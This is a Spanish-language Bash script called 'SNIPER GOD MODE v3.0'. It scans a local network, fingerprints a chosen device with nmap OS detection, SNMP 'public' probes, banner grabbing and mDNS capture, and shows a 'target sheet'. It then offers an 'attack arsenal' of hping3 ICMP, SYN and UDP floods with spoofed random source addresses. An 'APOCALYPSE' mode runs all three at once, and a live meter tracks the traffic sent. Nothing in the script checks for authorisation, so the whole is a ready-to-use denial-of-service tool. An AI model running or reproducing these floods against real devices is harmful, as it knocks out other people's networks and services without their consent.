#!/bin/bash
# ==========================================
#   SNIPER GOD MODE v3.0 - ULTRA HUNTER
#   Creador: BLEXS
# ==========================================

NC='\033[0m'

# ==========================================
# SELECTOR DE PALETA
# ==========================================
clear
echo ""
echo "  ╔══════════════════════════════════════╗"
echo "  ║       SELECCIONA TU PALETA           ║"
echo "  ╚══════════════════════════════════════╝"
echo ""
echo "  [1] 🔴 BLOOD  — Rojo / Naranja / Blanco"
echo "  [2] 🟢 MATRIX — Verde Neon / Cyan"
echo "  [3] 🔵 GHOST  — Azul / Morado / Blanco"
echo "  [4] 🟡 GOLD   — Amarillo / Dorado"
echo "  [5] 🩶 SHADOW — Gris / Blanco / Rojo"
echo ""
read -p "  Paleta [1-5]: " PALETTE_CHOICE

case "$PALETTE_CHOICE" in
    1) C1='\033[0;31m'; C2='\033[0;33m'; C3='\033[1;37m'; C4='\033[1;31m' ;;
    2) C1='\033[0;32m'; C2='\033[0;36m'; C3='\033[1;32m'; C4='\033[1;36m' ;;
    3) C1='\033[0;34m'; C2='\033[0;35m'; C3='\033[1;34m'; C4='\033[1;35m' ;;
    4) C1='\033[1;33m'; C2='\033[0;33m'; C3='\033[1;37m'; C4='\033[1;33m' ;;
    5) C1='\033[1;30m'; C2='\033[1;37m'; C3='\033[0;37m'; C4='\033[0;31m' ;;
    *) C1='\033[0;32m'; C2='\033[0;36m'; C3='\033[1;32m'; C4='\033[1;36m' ;;
esac

# ==========================================
# ROOT CHECK
# ==========================================
if [ "$EUID" -ne 0 ]; then
    echo -e "${C4}[!] Error: Requiere sudo.${NC}"
    exit 1
fi

# ==========================================
# DEPENDENCIAS
# ==========================================
clear
echo -e "${C1}╔══════════════════════════════════════════╗${NC}"
echo -e "${C1}║       ⚙️  VERIFICANDO ARSENAL             ║${NC}"
echo -e "${C1}╚══════════════════════════════════════════╝${NC}"

DEPENDENCIES=(arp-scan nmap hping3 bc nbtscan curl tcpdump snmp)
UPDATE_DONE=false

for tool in "${DEPENDENCIES[@]}"; do
    echo -ne "   ${C2}[*]${NC} Buscando $tool... "
    if ! command -v "$tool" &>/dev/null; then
        echo -e "${C4}[INSTALANDO]${NC}"
        if [ "$UPDATE_DONE" = false ]; then apt-get update -qq; UPDATE_DONE=true; fi
        apt-get install -y "$tool" >/dev/null 2>&1
        command -v "$tool" &>/dev/null && echo -e "   ${C3}[✔] Instalado${NC}" || echo -e "   ${C4}[✘] Opcional, no disponible${NC}"
    else
        echo -e "${C3}[✔] OK${NC}"
    fi
done

echo -ne "   ${C2}[*]${NC} Buscando avahi-browse... "
if ! command -v avahi-browse &>/dev/null; then
    apt-get install -y avahi-utils avahi-daemon >/dev/null 2>&1
    command -v avahi-browse &>/dev/null && echo -e "${C3}[✔] OK${NC}" || echo -e "${C4}[✘] Opcional${NC}"
else
    echo -e "${C3}[✔] OK${NC}"
fi

echo -ne "   ${C2}[*]${NC} Buscando netcat... "
if ! command -v nc &>/dev/null; then
    apt-get install -y netcat-openbsd >/dev/null 2>&1
    command -v nc &>/dev/null && echo -e "${C3}[✔] OK${NC}" || echo -e "${C4}[✘] Opcional${NC}"
else
    echo -e "${C3}[✔] OK${NC}"
fi

OUI_DB="/tmp/oui_db.txt"
echo -ne "   ${C2}[*]${NC} OUI Database... "
if [ ! -s "$OUI_DB" ]; then
    curl -s --max-time 8 "https://gitlab.com/wireshark/wireshark/-/raw/master/manuf" -o "$OUI_DB" 2>/dev/null
    [ -s "$OUI_DB" ] && echo -e "${C3}[✔] Descargada${NC}" || echo -e "${C4}[✘] Sin internet, usando arp-scan${NC}"
else
    echo -e "${C3}[✔] Cacheada${NC}"
fi

echo -e "\n${C3}✔ Arsenal listo.${NC}"
sleep 1

# ==========================================
# TRAP
# ==========================================
trap_ctrl_c() {
    echo -e "\n${C4}[!] Deteniendo todo...${NC}"
    kill $(jobs -p) 2>/dev/null
    pkill -f tcpdump 2>/dev/null
    rm -f /tmp/targets.txt /tmp/deep_scan.txt /tmp/mdns_cap.txt /tmp/nse_scan.txt 2>/dev/null
    tput cnorm
    exit 0
}
trap trap_ctrl_c SIGINT

# ==========================================
# OUI LOOKUP EXTENDIDO
# ==========================================
oui_lookup() {
    local MAC="$1"
    local OUI
    OUI=$(echo "$MAC" | tr '[:lower:]' '[:upper:]' | tr -d ':' | cut -c1-6)
    local FMT="${OUI:0:2}:${OUI:2:2}:${OUI:4:2}"
    local RES=""
    [ -s "$OUI_DB" ] && RES=$(grep -i "^$FMT" "$OUI_DB" 2>/dev/null | awk '{$1=""; print $0}' | sed 's/^ //' | head -n1)
    [ -z "$RES" ] && echo "Desconocido" || echo "$RES"
}

# ==========================================
# BANNER GRABBING
# ==========================================
banner_grab() {
    local IP="$1"
    local RESULT="N/A"
    local PORTS=(80 8080 8443 443 22 21 23 7547)
    for PORT in "${PORTS[@]}"; do
        local B
        B=$(timeout 2 bash -c "echo -e 'HEAD / HTTP/1.0\r\n\r\n' | nc -w 2 $IP $PORT 2>/dev/null" 2>/dev/null | grep -i "^Server:\|^X-Powered\|^WWW" | head -n1 | tr -d '\r')
        if [ -n "$B" ]; then
            RESULT="Puerto $PORT: $B"
            break
        fi
    done
    echo "$RESULT"
}

# ==========================================
# MDNS CAPTURA PASIVA
# ==========================================
capture_mdns() {
    local IP="$1"
    local IFACE="$2"
    local RESULT="N/A"
    if command -v tcpdump &>/dev/null; then
        timeout 4 tcpdump -i "$IFACE" -n "udp port 5353" -l 2>/dev/null | grep -i "$IP" > /tmp/mdns_cap.txt 2>/dev/null &
        sleep 4
        local L
        L=$(grep -i "PTR\|TXT\|apple\|iphone\|ipad" /tmp/mdns_cap.txt 2>/dev/null | head -n1)
        [ -n "$L" ] && RESULT="$L"
    fi
    echo "$RESULT"
}

# ==========================================
# BONJOUR HUNT
# ==========================================
bonjour_hunt() {
    local RESULT="N/A"
    if command -v avahi-browse &>/dev/null; then
        local OUT
        OUT=$(timeout 5 avahi-browse -a -t -r -p 2>/dev/null | grep -i "apple\|iphone\|ipad\|_apple\|macbook" | head -n2)
        [ -n "$OUT" ] && RESULT="$OUT"
    fi
    echo "$RESULT"
}

# ==========================================
# SNMP PROBE
# ==========================================
snmp_probe() {
    local IP="$1"
    local RESULT="N/A"
    if command -v snmpget &>/dev/null; then
        local D N
        D=$(timeout 3 snmpget -v 2c -c public -Ovq "$IP" 1.3.6.1.2.1.1.1.0 2>/dev/null | tr -d '"')
        N=$(timeout 3 snmpget -v 2c -c public -Ovq "$IP" 1.3.6.1.2.1.1.5.0 2>/dev/null | tr -d '"')
        [ -n "$D" ] && RESULT="$D"
        [ -n "$N" ] && RESULT="$RESULT | Host: $N"
    fi
    echo "$RESULT"
}

# ==========================================
# TOPOLOGÍA TRACEROUTE
# ==========================================
topo_trace() {
    local IP="$1"
    local T
    T=$(traceroute -n -m 5 -w 1 "$IP" 2>/dev/null | tail -n +2 | awk '{print $1"."$2}' | tr '\n' ' → ')
    [ -z "$T" ] && T="N/A"
    echo "$T"
}

# ==========================================
# IDENTIFICACIÓN PROFUNDA
# ==========================================
identify_device() {
    local IP="$1"
    local VENDOR="$2"
    local IFACE="$3"

    echo ""
    echo -e "${C1}╔══════════════════════════════════════════════╗${NC}"
    echo -e "${C1}║      🔬  ANÁLISIS PROFUNDO: $IP${NC}"
    echo -e "${C1}╚══════════════════════════════════════════════╝${NC}"

    echo -e "  ${C2}[NMAP Base]${NC} Escaneando puertos..."
    nmap -sS -sV -O --osscan-limit --max-retries 2 -T4 \
        -p 21,22,23,53,80,139,443,445,548,631,3389,3689,5000,5353,7000,8080,8443,9100,49152,62078 \
        "$IP" > /tmp/deep_scan.txt 2>/dev/null

    echo -e "  ${C2}[NSE Scripts]${NC} smb-os, http-header, nbstat..."
    nmap -sV --script=smb-os-discovery,http-server-header,nbstat \
        -p 80,139,443,445,548 --max-retries 1 -T4 "$IP" >> /tmp/deep_scan.txt 2>/dev/null

    RAW=$(cat /tmp/deep_scan.txt)
    OPEN_PORTS=$(grep "open" /tmp/deep_scan.txt | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//')
    [ -z "$OPEN_PORTS" ] && OPEN_PORTS="Ninguno"

    SERVICES=$(grep "open" /tmp/deep_scan.txt | awk '{printf "%s/%s ", $1, $3}')
    [ -z "$SERVICES" ] && SERVICES="Sin servicios visibles"

    OS_LINE=$(grep -i "OS details:\|Running:\|Aggressive OS" /tmp/deep_scan.txt | head -n1 | cut -d: -f2- | sed 's/^ //' | cut -d',' -f1)
    [ -z "$OS_LINE" ] && OS_LINE="No detectado"

    SMB_OS=$(grep -i "OS:" /tmp/deep_scan.txt | grep -iv "^#\|cpe" | head -n1 | cut -d: -f2- | sed 's/^ //')
    [ -n "$SMB_OS" ] && OS_LINE="$SMB_OS (via SMB)"

    TTL_VALUE=$(ping -c 1 -W 1 "$IP" 2>/dev/null | grep -oP 'ttl=\K[0-9]+')
    if [ -n "$TTL_VALUE" ]; then
        if   [ "$TTL_VALUE" -le 64 ];  then OS_TTL="Linux/Android/iOS (TTL=$TTL_VALUE)"
        elif [ "$TTL_VALUE" -le 128 ]; then OS_TTL="Windows (TTL=$TTL_VALUE)"
        else OS_TTL="Router/BSD (TTL=$TTL_VALUE)"; fi
    else TTL_VALUE="N/A"; OS_TTL="N/A"; fi

    NETBIOS="N/A"
    if command -v nbtscan &>/dev/null; then
        NB=$(nbtscan -r "$IP" 2>/dev/null | grep -v "^IP\|^-\|Sendto\|querying" | awk '{print $2}' | head -n1)
        [ -n "$NB" ] && NETBIOS="$NB"
    fi

    echo -e "  ${C2}[mDNS]${NC} Captura pasiva (4s)..."
    MDNS_INFO=$(capture_mdns "$IP" "$IFACE")

    echo -e "  ${C2}[Bonjour]${NC} Buscando servicios Apple..."
    BONJOUR=$(bonjour_hunt)

    echo -e "  ${C2}[Banner]${NC} Capturando banners HTTP..."
    BANNER=$(banner_grab "$IP")

    echo -e "  ${C2}[SNMP]${NC} Probando comunidad public..."
    SNMP=$(snmp_probe "$IP")

    echo -e "  ${C2}[Topo]${NC} Trazando ruta..."
    TOPO=$(topo_trace "$IP")

    MAC_RAW=$(grep "$IP" /tmp/targets.txt 2>/dev/null | awk '{print $2}' | head -n1)
    if [ -n "$MAC_RAW" ] && [ -s "$OUI_DB" ]; then
        EXT=$(oui_lookup "$MAC_RAW")
        [ "$EXT" != "Desconocido" ] && VENDOR="$EXT (OUI extendido)"
    fi

    # --- MOTOR DE IDENTIFICACIÓN ---
    CONCLUSION="Dispositivo Desconocido"
    ICONO="❓"
    VU=$(echo "$VENDOR" | tr '[:lower:]' '[:upper:]')

    if   echo "$OPEN_PORTS" | grep -q "62078";         then CONCLUSION="iPhone / iPad (Lockdown port)"; ICONO="📱"
    elif echo "$OPEN_PORTS" | grep -q "548";            then CONCLUSION="Mac (AFP activo)"; ICONO="🖥️"
    elif echo "$OPEN_PORTS" | grep -q "3389";           then CONCLUSION="Windows (RDP activo)"; ICONO="💻"
    elif echo "$OPEN_PORTS" | grep -q "9100";           then CONCLUSION="Impresora (Raw Print)"; ICONO="🖨️"
    elif echo "$OPEN_PORTS" | grep -q "631";            then CONCLUSION="Impresora (IPP/CUPS)"; ICONO="🖨️"
    elif echo "$RAW" | grep -qi "iphone";               then CONCLUSION="iPhone"; ICONO="📱"
    elif echo "$RAW" | grep -qi "ipad";                 then CONCLUSION="iPad"; ICONO="📱"
    elif echo "$RAW" | grep -qi "apple tv";             then CONCLUSION="Apple TV"; ICONO="📺"
    elif echo "$RAW" | grep -qi "macbook";              then CONCLUSION="MacBook"; ICONO="💻"
    elif echo "$RAW" | grep -qi "mac os\|macos\|darwin"; then CONCLUSION="Mac (macOS)"; ICONO="🖥️"
    elif echo "$RAW" | grep -qi "android";              then CONCLUSION="Android"; ICONO="📱"
    elif echo "$RAW" | grep -qi "windows";              then CONCLUSION="Windows"; ICONO="💻"
    elif echo "$RAW" | grep -qi "linux";                then CONCLUSION="Linux"; ICONO="🖥️"
    elif echo "$RAW" | grep -qi "cisco";                then CONCLUSION="Cisco Router/Switch"; ICONO="🌐"
    elif echo "$RAW" | grep -qi "mikrotik";             then CONCLUSION="MikroTik Router"; ICONO="🌐"
    elif echo "$RAW" | grep -qi "raspberry";            then CONCLUSION="Raspberry Pi"; ICONO="🖥️"
    elif echo "$OPEN_PORTS" | grep -q "3689";           then CONCLUSION="Apple iTunes/AirPlay Server"; ICONO="📺"
    elif echo "$OPEN_PORTS" | grep -q "5000";           then CONCLUSION="Apple AirPlay"; ICONO="📺"
    elif [[ "$VU" == *"APPLE"* ]];                      then CONCLUSION="Apple (Firewall activo)"; ICONO="🍏"
    elif echo "$OPEN_PORTS" | grep -q "445";            then CONCLUSION="PC Windows (SMB)"; ICONO="💻"
    elif [[ "$VU" == *"SAMSUNG"* ]];                    then CONCLUSION="Samsung (Android)"; ICONO="📱"
    elif [[ "$VU" == *"XIAOMI"* ]];                     then CONCLUSION="Xiaomi (Android)"; ICONO="📱"
    elif [[ "$VU" == *"HUAWEI"* ]];                     then CONCLUSION="Huawei (Android/Router)"; ICONO="📱"
    elif [[ "$VU" == *"TP-LINK"* ]];                    then CONCLUSION="TP-Link Router/AP"; ICONO="🌐"
    elif [[ "$VU" == *"NETGEAR"* ]];                    then CONCLUSION="Netgear Router"; ICONO="🌐"
    elif [[ "$VU" == *"MIKROTIK"* ]];                   then CONCLUSION="MikroTik Router"; ICONO="🌐"
    elif [[ "$VU" == *"ASUS"* ]];                       then CONCLUSION="Asus (PC/Router)"; ICONO="💻"
    elif [[ "$VU" == *"INTEL"* || "$VU" == *"REALTEK"* ]]; then CONCLUSION="PC (Intel/Realtek NIC)"; ICONO="💻"
    elif [[ "$VU" == *"AMAZON"* ]];                     then CONCLUSION="Amazon Echo/Fire TV"; ICONO="📺"
    elif [[ "$VU" == *"GOOGLE"* ]];                     then CONCLUSION="Google Chromecast/Home"; ICONO="📺"
    elif [[ "$VU" == *"SONY"* ]];                       then CONCLUSION="Sony (TV/PlayStation)"; ICONO="📺"
    elif [[ "$VU" == *"LG"* ]];                         then CONCLUSION="LG Smart TV"; ICONO="📺"
    elif [ "$OS_TTL" != "N/A" ];                        then CONCLUSION="Probable $OS_TTL"; ICONO="❓"
    fi

    FINAL_HOST="N/A"
    [ "$NETBIOS" != "N/A" ] && FINAL_HOST="$NETBIOS"
    [ "$MDNS_INFO" != "N/A" ] && FINAL_HOST="$MDNS_INFO"

    echo ""
    echo -e "${C1}╔══════════════════════════════════════════════════════════╗${NC}"
    echo -e "${C1}║                🎯  FICHA DEL OBJETIVO                   ║${NC}"
    echo -e "${C1}╠══════════════════════════════════════════════════════════╣${NC}"
    echo -e "${C1}║${NC} ${C3}IP:${NC}           $IP"
    echo -e "${C1}║${NC} ${C3}MAC Vendor:${NC}   $VENDOR"
    echo -e "${C1}║${NC} ${C3}Hostname:${NC}     $FINAL_HOST"
    echo -e "${C1}║${NC} ${C3}mDNS:${NC}         ${MDNS_INFO}"
    echo -e "${C1}║${NC} ${C3}Bonjour:${NC}      ${BONJOUR}"
    echo -e "${C1}║${NC} ${C3}SNMP:${NC}         ${SNMP}"
    echo -e "${C1}║${NC} ${C3}OS Nmap:${NC}      $OS_LINE"
    echo -e "${C1}║${NC} ${C3}TTL Deducido:${NC} $OS_TTL"
    echo -e "${C1}║${NC} ${C3}Puertos:${NC}      ${C4}$OPEN_PORTS${NC}"
    echo -e "${C1}║${NC} ${C3}Servicios:${NC}    $SERVICES"
    echo -e "${C1}║${NC} ${C3}Banner HTTP:${NC}  $BANNER"
    echo -e "${C1}║${NC} ${C3}Ruta Red:${NC}     $TOPO"
    echo -e "${C1}╠══════════════════════════════════════════════════════════╣${NC}"
    echo -e "${C1}║${NC} ${C3}DISPOSITIVO:${NC}  ${C4}$ICONO  $CONCLUSION${NC}"
    echo -e "${C1}╚══════════════════════════════════════════════════════════╝${NC}"
}

# ==========================================
# BUCLE PRINCIPAL
# ==========================================
while true; do
    clear
    echo -e "${C1}╔══════════════════════════════════════════╗${NC}"
    echo -e "${C1}║       🎛️  SELECTOR DE INTERFAZ           ║${NC}"
    echo -e "${C1}╚══════════════════════════════════════════╝${NC}"

    AVAILABLE_IFACES=$(ip -o link show | awk -F': ' '{print $2}' | grep -v "lo")
    i=1
    unset IFACE_MAP
    declare -A IFACE_MAP

    for iface in $AVAILABLE_IFACES; do
        IP_ADDR=$(ip -o -f inet addr show dev "$iface" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
        [ -z "$IP_ADDR" ] && IP_ADDR="Sin IP"
        COL=$C3
        [[ "$IP_ADDR" == "Sin IP" ]] && COL=$C4
        echo -e "  [$i] ${COL}$iface${NC}  →  $IP_ADDR"
        IFACE_MAP[$i]=$iface
        ((i++))
    done

    echo ""
    echo -e "  [Q] ${C4}Salir${NC}"
    DEFAULT_IFACE=$(ip route | grep default | awk '{print $5}' | head -n1)
    read -rp $'\nSelecciona NÚMERO (Enter para '"$DEFAULT_IFACE"'): ' SELECTION

    [[ "$SELECTION" == "q" || "$SELECTION" == "Q" ]] && tput cnorm && exit 0
    if [ -z "$SELECTION" ]; then IFACE=$DEFAULT_IFACE
    elif [[ "$SELECTION" =~ ^[0-9]+$ ]] && [ -n "${IFACE_MAP[$SELECTION]}" ]; then IFACE=${IFACE_MAP[$SELECTION]}
    else IFACE=$SELECTION; fi

    MY_IP=$(ip -o -f inet addr show dev "$IFACE" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
    if [ -z "$MY_IP" ]; then
        echo -e "\n${C4}[!] Interfaz sin IP.${NC}"
        read -rp "Enter para continuar..."
        continue
    fi

    # ==========================================
    # BUCLE ESCÁNER
    # ==========================================
    while true; do
        clear
        echo -e "${C1}╔══════════════════════════════════════════════════════════╗${NC}"
        echo -e "${C1}║  🔭  RED: $IFACE  |  MI IP: $MY_IP${NC}"
        echo -e "${C1}╚══════════════════════════════════════════════════════════╝${NC}"
        echo -e "  ${C2}[*]${NC} Escaneando hosts activos..."

        HOSTS_FILE="/tmp/targets.txt"
        arp-scan --localnet --interface="$IFACE" --ignoredups --retry=3 > "$HOSTS_FILE" 2>/dev/null
        COUNT=$(grep -c -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE" 2>/dev/null || echo 0)

        if [ "$COUNT" -eq 0 ]; then
            echo -e "  ${C2}[!] Fallback Nmap...${NC}"
            SUBNET=$(ip -o -f inet addr show dev "$IFACE" | awk '{print $4}' | head -n1)
            nmap -sn -n "$SUBNET" | grep "Nmap scan report" | awk '{print $5"\t00:00:00:00:00:00\t(Desconocido)"}' > "$HOSTS_FILE"
        fi

        unset IP_LIST VENDOR_LIST
        declare -a IP_LIST
        declare -a VENDOR_LIST
        c=1

        echo ""
        printf "${C3}%-5s %-20s %-20s %-4s %-25s${NC}\n" " #" "IP" "MAC" "" "FABRICANTE"
        echo -e "${C1}──────────────────────────────────────────────────────────────${NC}"

        while read -r line; do
            if [[ "$line" =~ ([0-9]{1,3}\.){3}[0-9]{1,3} ]]; then
                IP=$(echo "$line" | awk '{print $1}')
                MAC=$(echo "$line" | awk '{print $2}')
                VENDOR=$(echo "$line" | cut -f3-)
                VU=$(echo "$VENDOR" | tr '[:lower:]' '[:upper:]')

                QI="❓"
                [[ "$VU" == *"APPLE"* ]] && QI="🍏"
                [[ "$VU" == *"SAMSUNG"* || "$VU" == *"XIAOMI"* || "$VU" == *"HUAWEI"* ]] && QI="📱"
                [[ "$VU" == *"INTEL"* || "$VU" == *"REALTEK"* || "$VU" == *"ASUS"* ]] && QI="💻"
                [[ "$VU" == *"TP-LINK"* || "$VU" == *"CISCO"* || "$VU" == *"NETGEAR"* || "$VU" == *"MIKROTIK"* ]] && QI="🌐"
                [[ "$VU" == *"AMAZON"* || "$VU" == *"GOOGLE"* || "$VU" == *"SONY"* || "$VU" == *"LG"* ]] && QI="📺"

                IP_LIST[$c]=$IP
                VENDOR_LIST[$c]=$VENDOR
                printf "${C2}[%d]${NC}  %-20s %-20s %s  %-25s\n" "$c" "$IP" "$MAC" "$QI" "${VENDOR:0:25}"
                ((c++))
            fi
        done < <(grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")

        echo -e "${C1}──────────────────────────────────────────────────────────────${NC}"
        echo -e "\n${C2}Hosts encontrados: ${C3}$((c-1))${NC}\n"
        echo -e "  [r] ${C2}Refrescar${NC}  |  [m] ${C1}Cambiar interfaz${NC}  |  [q] ${C4}Salir${NC}"
        echo ""
        read -rp "🎯 Selecciona número de objetivo: " TARGET_INDEX

        [[ "$TARGET_INDEX" == "q" ]] && tput cnorm && exit 0
        if [[ "$TARGET_INDEX" == "m" ]]; then TARGET_INDEX="MENU"; break; fi
        [[ "$TARGET_INDEX" == "r" ]] && continue

        if [[ "$TARGET_INDEX" =~ ^[0-9]+$ ]] && [ "$TARGET_INDEX" -gt 0 ] && [ "$TARGET_INDEX" -lt "$c" ]; then
            TARGET_IP=${IP_LIST[$TARGET_INDEX]}
            TARGET_VENDOR=${VENDOR_LIST[$TARGET_INDEX]}
            break
        else
            echo -e "${C4}[!] Selección inválida.${NC}"
            sleep 1
            continue
        fi
    done

    [ "$TARGET_INDEX" == "MENU" ] && continue

    # ==========================================
    # ANÁLISIS PROFUNDO
    # ==========================================
    identify_device "$TARGET_IP" "$TARGET_VENDOR" "$IFACE"

    # ==========================================
    # STRESS TEST
    # ==========================================
    echo ""
    read -rp "💣 ¿Iniciar STRESS TEST? (s/n): " CONFIRM
    [[ "$CONFIRM" != "s" ]] && continue

    echo ""
    echo -e "${C1}╔═══════════════════════════════════════════════╗${NC}"
    echo -e "${C1}║           🔥  ARSENAL DE ATAQUE              ║${NC}"
    echo -e "${C1}╠═══════════════════════════════════════════════╣${NC}"
    echo -e "${C1}║${NC}  [1] 🧊 ICMP Flood        — Nivel 1          ${C1}║${NC}"
    echo -e "${C1}║${NC}  [2] ⚡ SYN Flood         — Nivel 2          ${C1}║${NC}"
    echo -e "${C1}║${NC}  [3] 🌊 UDP Flood         — Nivel 3          ${C1}║${NC}"
    echo -e "${C1}║${NC}  [4] 🎲 ULTRA RANDOM      — Nivel 4          ${C1}║${NC}"
    echo -e "${C1}║${NC}  [5] ${C4}☠️  APOCALYPSE        — NIVEL MAX${NC}     ${C1}║${NC}"
    echo -e "${C1}╚═══════════════════════════════════════════════╝${NC}"
    echo ""
    read -rp "Opción [1-5]: " OPT

    kill $(jobs -p) 2>/dev/null

    case $OPT in
        1) hping3 --icmp --flood --rand-source "$TARGET_IP" >/dev/null 2>&1 & ;;
        2) hping3 -S -p 80 --flood --rand-source "$TARGET_IP" >/dev/null 2>&1 & ;;
        3) hping3 --udp -p 53 --flood --rand-source "$TARGET_IP" >/dev/null 2>&1 & ;;
        4) hping3 -S --flood --rand-source -d 120 --rand-dest -I "$IFACE" "$TARGET_IP" >/dev/null 2>&1 & ;;
        5)
            hping3 -S --flood --rand-source -p 80 "$TARGET_IP" >/dev/null 2>&1 &
            hping3 --udp --flood -d 1400 -p 53 "$TARGET_IP" >/dev/null 2>&1 &
            hping3 --icmp --flood --rand-source "$TARGET_IP" >/dev/null 2>&1 &
            echo -e "${C4}[!] APOCALYPSE — 3 vectores simultáneos activos${NC}"
            ;;
        *) echo -e "${C4}[!] Opción inválida.${NC}"; sleep 1; continue ;;
    esac

    tput civis
    clear

    if [ ! -f "/sys/class/net/$IFACE/statistics/tx_bytes" ]; then
        echo -e "${C4}[!] No se pueden leer estadísticas de $IFACE${NC}"
        kill $(jobs -p) 2>/dev/null
        tput cnorm
        continue
    fi

    TX_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
    PKT_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
    START_TIME=$(date +%s)
    TOTAL_BYTES=0
    NIVEL_TEXTO=("" "ICMP Flood" "SYN Flood" "UDP Flood" "Ultra Random" "☠️  APOCALYPSE")

    echo -e "${C4}╔══════════════════════════════════════════════╗${NC}"
    echo -e "${C4}║       🚀  ATAQUE EN CURSO${NC}"
    echo -e "${C4}╠══════════════════════════════════════════════╣${NC}"
    echo -e "${C4}║${NC} Modo:   ${C3}${NIVEL_TEXTO[$OPT]}${NC}"
    echo -e "${C4}║${NC} Target: ${C3}${TARGET_IP}${NC}"
    echo -e "${C4}╚══════════════════════════════════════════════╝${NC}"
    echo -e "${C2}  Ctrl+C para detener${NC}"
    echo ""; echo ""; echo ""; echo ""; echo ""; echo ""

    while true; do
        TX_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
        PKT_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
        BPS=$((TX_NOW - TX_PREV))
        PPS=$((PKT_NOW - PKT_PREV))
        TOTAL_BYTES=$((TOTAL_BYTES + BPS))
        ELAPSED=$(( $(date +%s) - START_TIME ))
        TX_PREV=$TX_NOW
        PKT_PREV=$PKT_NOW

        if command -v bc &>/dev/null; then
            MBPS=$(echo "scale=2; $BPS / 1048576" | bc)
            TOTAL_MB=$(echo "scale=2; $TOTAL_BYTES / 1048576" | bc)
        else
            MBPS=$((BPS / 1048576))
            TOTAL_MB=$((TOTAL_BYTES / 1048576))
        fi

        BARS=$(( PPS / 500 ))
        [ "$BARS" -gt 30 ] && BARS=30
        BAR_STR=""
        for ((b=0; b<BARS; b++)); do BAR_STR+="█"; done
        for ((b=BARS; b<30; b++)); do BAR_STR+="░"; done

        echo -e "\033[7A"
        echo -e "  ⏱️  Tiempo:        ${C3}${ELAPSED}s${NC}                      "
        echo -e "  💣 Paquetes/seg:   ${C4}${PPS} pps${NC}                  "
        echo -e "  📉 Tráfico/seg:    ${C2}${MBPS} MB/s${NC}                 "
        echo -e "  📦 Total enviado:  ${C2}${TOTAL_MB} MB${NC}               "
        echo -e "  🎯 Target:         ${C3}${TARGET_IP}${NC}                 "
        echo -e "  🔥 Modo:           ${C4}${NIVEL_TEXTO[$OPT]}${NC}          "
        echo -e "  ${C4}[${BAR_STR}]${NC}                              "
        sleep 1
    done

done
# Creador: BLEXS
